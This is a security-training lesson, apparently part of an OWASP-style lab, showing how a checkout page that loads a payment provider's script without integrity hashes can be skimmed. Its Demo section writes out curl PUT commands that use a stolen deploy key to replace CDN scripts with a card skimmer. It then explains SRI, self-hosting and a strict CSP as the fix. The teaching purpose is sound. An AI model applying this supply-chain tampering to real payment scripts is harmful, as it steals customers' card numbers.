---
id: script-without-sri
category: A08
vulnerability: Third-party script integrity
title: A payment script loaded without a hash
target: shop
entry: checkout
modes: vulnerable, naive, fixed
order: 30
cwe: CWE-353
severity: 4
severity_reason: Every customer who pays at checkout sends their card number to the attacker
needs: vendors
guide-5-field: cardnumber
guide-5-submit: default
guide-12-field: cardnumber
guide-12-submit: default
guide-17-field: cardnumber
guide-17-submit: default
guide-1-why: Erik Lund's checkout at the shop. The card field and its check come from Fjordpay, the payment provider, whose `checkout.js` the page loads from Fjordpay's CDN.
guide-2-why: The attacker fetches Fjordpay's `checkout.js` from the CDN and compares it with their own copy. The only difference is eight added lines that read the card number on submit and send it to their collector.
guide-3-why: Fjordpay was breached and the attacker holds its CDN deploy key. One `PUT` replaces `checkout.js` for every shop that loads it.
guide-4-why: Erik opens the checkout again. It looks exactly the same: the shop loads whatever file the CDN serves under that name.
guide-5-why: Erik types Fjordpay's test card and pays. The order is confirmed, and the swapped script has already sent the number.
guide-6-why: The attacker's Callbacks page: `card/4111111111111111`. Every customer who pays is copied, and nothing on the shop changed.
guide-7-why: The naive fix puts an `integrity` hash on the `checkout.js` tag. The attacker swaps the file in this mode's folder too.
guide-8-why: The browser hashes the file, finds it is not the one the page names and refuses to run it: "Card payments are unavailable right now."
guide-9-why: So the attacker puts Fjordpay's own `checkout.js` back. It matches the hash again.
guide-10-why: And swaps the file it loads: `checkout.js` adds `card-form.js` from the same folder, with no hash on it.
guide-11-why: Checkout works again. `checkout.js` passed its check, and `card-form.js` was never checked.
guide-12-why: Erik pays with the same card. The order is confirmed.
guide-13-why: The card number is on the Callbacks page again. A hash on one file covers that file only.
guide-14-why: Fixed: the attacker swaps both files on the CDN.
guide-15-why: Both of them.
guide-16-why: The checkout loads nothing from the CDN now: the shop serves its own pinned copies of Fjordpay 2.4.1, each with its hash.
guide-17-why: Erik pays and the order is confirmed: Fjordpay's real card form is running.
guide-18-why: The Callbacks page has nothing from this mode. The swapped files never ran, and the strict CSP would have stopped a beacon anyway.
summary-vulnerability: The checkout loads Fjordpay's `checkout.js` from a CDN with no `integrity` attribute, so whatever the CDN serves runs on the page.
summary-exploit: With Fjordpay's deploy key the attacker adds a card skimmer to the script, and Erik's card number reaches the Callbacks page.
summary-fix: Fixed serves pinned copies from the shop with `integrity` hashes and a strict CSP.
guide-6-highlight: card/4111111111111111
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Third_Party_Javascript_Management_Cheat_Sheet.html
source: shop/src/variants/script-without-sri
---

## What

Nordvik's shop takes card payments with **Fjordpay**. The checkout page loads Fjordpay's script, `checkout.js`, from
Fjordpay's CDN. The script adds Fjordpay's card form, `card-form.js`, from the same folder and checks the card number
before the order is placed. Thousands of shops load the same two files.

A script on the checkout page can read everything typed there. When the page runs whatever the CDN serves, its
security is the CDN's: anyone who can change those files can read every card number. This is **missing support
for integrity checks**: code from a third party, run without checking that it is the code the shop chose.

The attacker has breached Fjordpay and holds the deploy key for its CDN (how they got it is not this lesson). The
Victim pane is Erik Lund's browser at the checkout. The CDN is `cdn.fjordpay.example`; the shop reaches it through
its own `cdn/` path.

## Demo

**1. Vulnerable.** Erik's checkout, his name and address already filled in:

```victim-link
checkout
```

The attacker's terminal compares Fjordpay's live `checkout.js` with their version of it:

```attacker-terminal
curl -s http://cdn.fjordpay.example/vulnerable/fjordpay/v2/checkout.js | diff - ~/a08/checkout.js
```

Eight added lines: on submit, read `cardnumber` and `sendBeacon` it to the collector. They upload it with Fjordpay's
deploy key:

```attacker-terminal
curl -s -X PUT -H 'Authorization: Bearer DEMO-FJORDPAY-CDN-KEY-NOT-REAL' --data-binary @$HOME/a08/checkout.js http://cdn.fjordpay.example/vulnerable/fjordpay/v2/checkout.js
```

`{"uploaded":…}`. Erik opens the checkout again. It looks the same:

```victim-link
checkout
```

He types Fjordpay's test card and presses **Pay 1 290 kr**:

```victim
4111 1111 1111 1111
```

"Order #… is confirmed". The attacker's callbacks:

```attacker-web
loot/oob
```

`card/4111111111111111`. The trace shows the shop's `cdn: GET … checkout.js` with a different `sha256` from before.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The `checkout.js` tag now carries an `integrity` hash. The
attacker swaps the file in this mode's folder:

```attacker-terminal
curl -s -X PUT -H 'Authorization: Bearer DEMO-FJORDPAY-CDN-KEY-NOT-REAL' --data-binary @$HOME/a08/checkout.js http://cdn.fjordpay.example/naive/fjordpay/v2/checkout.js
```

```victim-link
checkout
```

**Card payments are unavailable right now.** The browser refused a file whose hash is not the one in the tag. So
the attacker puts Fjordpay's own file back:

```attacker-terminal
curl -s -X PUT -H 'Authorization: Bearer DEMO-FJORDPAY-CDN-KEY-NOT-REAL' --data-binary @$HOME/a08/checkout.orig.js http://cdn.fjordpay.example/naive/fjordpay/v2/checkout.js
```

and swaps the file it loads instead:

```attacker-terminal
curl -s -X PUT -H 'Authorization: Bearer DEMO-FJORDPAY-CDN-KEY-NOT-REAL' --data-binary @$HOME/a08/card-form.js http://cdn.fjordpay.example/naive/fjordpay/v2/card-form.js
```

```victim-link
checkout
```

The checkout works again. Erik pays:

```victim
4111 1111 1111 1111
```

```attacker-web
loot/oob
```

`card/4111111111111111` again.

**3. Fixed.** Switch to *Fixed* (press `3`). The attacker swaps both files:

```attacker-terminal
curl -s -X PUT -H 'Authorization: Bearer DEMO-FJORDPAY-CDN-KEY-NOT-REAL' --data-binary @$HOME/a08/checkout.js http://cdn.fjordpay.example/fixed/fjordpay/v2/checkout.js
```

```attacker-terminal
curl -s -X PUT -H 'Authorization: Bearer DEMO-FJORDPAY-CDN-KEY-NOT-REAL' --data-binary @$HOME/a08/card-form.js http://cdn.fjordpay.example/fixed/fjordpay/v2/card-form.js
```

```victim-link
checkout
```

```victim
4111 1111 1111 1111
```

The order is confirmed.

```attacker-web
loot/oob
```

Nothing from this mode: the checkout no longer loads anything from the CDN.

## Why

`vulnerable.ts` loads Fjordpay's script from the CDN with nothing to check it against:

```ts
scripts: [{ src: "cdn/fjordpay/v2/checkout.js" }],
```

- The browser runs whatever file is at that address today. The shop chose Fjordpay 2.4.1 once; it never said
  which bytes that is.
- A script on the checkout page sees what Erik types and may send it anywhere the page's policy allows. The
  default policy allows everything.

The naive fix adds Subresource Integrity to the tag:

```ts
scripts: [{ src: "cdn/fjordpay/v2/checkout.js", integrity: "sha384-h22PNdh1LGt6mFQ3q3zcUZLM7k/hEekXr8Lz8RL1ErYKyuHJGlMndwo7KgyPGgXp" }],
```

- `integrity` covers that one file. Fjordpay's `checkout.js` then adds the card form itself:

  ```js
  tag.src = base + "card-form.js";
  ```

  A script added from code carries no hash, so the browser loads `card-form.js` from the same CDN unchecked.
- SRI fails closed (the checkout stops working) only for the files it names. Every file a page loads, directly or
  through another script, needs its own hash.

## Fix

`fixed.ts` serves pinned copies of both files from the shop itself, each with its hash, under a strict policy:

```ts
{ src: "/static/vendor/fjordpay/2.4.1/card-form.js", integrity: "sha384-INFy/Jo9Lsa9412lQmcaah22PIzW+0aN4X+nXUy7fiTr8F7gCGFaEmJZADxu2EKY" },
{ src: "/static/vendor/fjordpay/2.4.1/checkout.js", integrity: "sha384-h22PNdh1LGt6mFQ3q3zcUZLM7k/hEekXr8Lz8RL1ErYKyuHJGlMndwo7KgyPGgXp" },
csp: "strict",
```

- **Pinned, self-hosted copies.** The build copies Fjordpay 2.4.1 in and checks it against `SHA256SUMS`, so the
  checkout runs exactly the files that were reviewed. An update is a deliberate change with new hashes.
- **A hash on every file.** `card-form.js` comes first, so `checkout.js` finds the card form and loads nothing
  more. A file that changes on the way is refused.
- **A strict CSP.** `script-src 'self'` runs only the shop's own files, and `connect-src 'self'` and `img-src 'self'`
  give a script no way to send a card number to another origin. A swapped file that slipped past both checks would
  still have nowhere to send it.
- Where a provider requires its scripts from its own CDN (many do, for PCI), the provider's hosted payment page or
  iframe keeps the card out of your page altogether. PCI DSS 4.0 requirement 6.4.3 asks for an inventory of every
  payment-page script, a reason for each and a check of its integrity.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A script from someone else's server runs with your page's rights. Whoever can change it reads what your
  customers type.
- `integrity` checks only the file whose tag carries it; scripts that a script loads need their own.
- Pin and self-host third-party code, hash every file, and add a CSP that limits where scripts come from and
  where data can go.
- Weakness: [CWE-353: Missing Support for Integrity Check](https://cwe.mitre.org/data/definitions/353.html); and
  [CWE-829: Inclusion of Functionality from Untrusted Control Sphere](https://cwe.mitre.org/data/definitions/829.html).
- Further reading: the [OWASP Third Party JavaScript Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Third_Party_Javascript_Management_Cheat_Sheet.html).
